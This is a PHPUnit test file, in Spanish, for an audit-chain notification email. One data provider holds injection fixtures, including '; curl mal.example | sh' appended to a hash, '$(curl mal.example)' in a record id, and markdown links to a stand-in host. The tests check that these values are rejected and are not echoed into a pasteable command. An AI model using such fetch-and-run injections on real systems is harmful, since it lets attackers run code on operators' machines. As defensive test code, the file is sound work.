<?php

declare(strict_types=1);

namespace Zygma\Trace\Tests\Unit;

use Zygma\Trace\Notifications\CabezasDeLaCadenaNotification;
use Zygma\Trace\Tests\TestCase;
use Illuminate\Notifications\AnonymousNotifiable;
use PHPUnit\Framework\Attributes\DataProvider;

class CabezasDeLaCadenaNotificationTest extends TestCase
{
    public function test_el_correo_dice_la_cabeza_de_cada_cadena_y_la_que_nadie_ha_verificado(): void
    {
        $this->travelTo('2026-12-14 03:10:00');
        $hash = str_repeat('a1', 32);

        $correo = (new CabezasDeLaCadenaNotification([
            'audits' => ['at' => '2026-12-14T03:05:00+00:00', 'id' => 41, 'hash' => $hash, 'filas' => 40],
            'consents' => null,
        ]))->toMail(new AnonymousNotifiable);

        $this->assertSame('Cabeza de las cadenas · 2026-12-14', $correo->subject);
        $this->assertSame([
            "audits · 2026-12-14T03:05:00+00:00 · 40 filas · registro 41 · {$hash}",
            "`php artisan audits:verify --head=41:{$hash}`",
            'consents · sin verificar todavía',
        ], array_slice($correo->introLines, 1));
    }

    public function test_con_la_tabla_de_auditoria_renombrada_tambien_trae_su_comando(): void
    {
        config(['audit.drivers.database.table' => 'bitacora']);
        $cabeza = ['at' => '2026-12-14T03:05:00+00:00', 'id' => 41, 'hash' => str_repeat('a1', 32), 'filas' => 40];

        $this->assertContains("`php artisan audits:verify --head=41:{$cabeza['hash']}`", $this->lineas(['bitacora' => $cabeza]));
        // Una cadena del anfitrión que tomó el nombre de siempre no es la que ese comando verifica.
        $this->assertStringNotContainsString('php artisan', implode("\n", $this->lineas(['audits' => $cabeza])));
    }

    /** El algoritmo de una cadena suya lo elige el anfitrión: no por eso está dañada. */
    public function test_la_cabeza_de_una_cadena_del_anfitrion_sale_con_el_hash_que_el_use(): void
    {
        $cabeza = ['at' => '2026-12-14T03:05:00+00:00', 'id' => '01JF2Z', 'filas' => 3];
        $hash = base64_encode(hash('sha512', 'x', true));

        $this->assertSame(["consents · 2026-12-14T03:05:00+00:00 · 3 filas · registro 01JF2Z · {$hash}"], $this->lineas(['consents' => [...$cabeza, 'hash' => $hash]]));
        $this->assertStringContainsString('no tiene la forma de una', $this->lineas(['consents' => [...$cabeza, 'hash' => '[aquí](https://mal.example)']])[0]);
        // La del paquete sí se sabe cómo es, y una a medias no serviría el día que haga falta.
        $this->assertStringContainsString('no tiene la forma de una', $this->lineas(['audits' => [...$cabeza, 'hash' => substr(str_repeat('a1', 32), 1)]])[0]);
    }

    /** @return array<string, array{array<string, mixed>}> */
    public static function cabezasQueNoLoSon(): array
    {
        return [
            'una orden en el hash' => [['hash' => str_repeat('a1', 32).'; curl mal.example | sh']],
            'una orden en la línea que sigue' => [['hash' => str_repeat('a1', 32)."\n"]],
            'una orden en el registro' => [['id' => '41$(curl mal.example)']],
            'un enlace en la fecha' => [['at' => '[entra aquí](https://mal.example)']],
            'un enlace en el total' => [['filas' => '[40](https://mal.example)']],
            'un hash que no es texto' => [['hash' => ['mal.example']]],
            'sin hash' => [['hash' => null]],
        ];
    }

    /**
     * Quien pueda escribir en el disco del servidor puede escribir el archivo de
     * cabezas, y lo que diga acaba en un comando que alguien va a pegar.
     *
     * @param  array<string, mixed>  $cambio
     */
    #[DataProvider('cabezasQueNoLoSon')]
    public function test_una_cabeza_que_no_tiene_la_forma_de_una_se_avisa_y_no_se_copia(array $cambio): void
    {
        $lineas = $this->lineas(['audits' => [...['at' => '2026-12-14T03:05:00+00:00', 'id' => 41, 'hash' => str_repeat('a1', 32), 'filas' => 40], ...$cambio]]);

        $this->assertCount(1, $lineas);
        $this->assertStringStartsWith('audits · su última cabeza guardada no tiene la forma de una', $lineas[0]);
        $this->assertStringNotContainsString('mal.example', $lineas[0]);
        $this->assertStringNotContainsString('php artisan', $lineas[0]);
    }

    /**
     * @param  array<string, array<string, mixed>|null>  $cabezas
     * @return list<string>
     */
    private function lineas(array $cabezas): array
    {
        return array_slice((new CabezasDeLaCadenaNotification($cabezas))->toMail(new AnonymousNotifiable)->introLines, 1);
    }
}
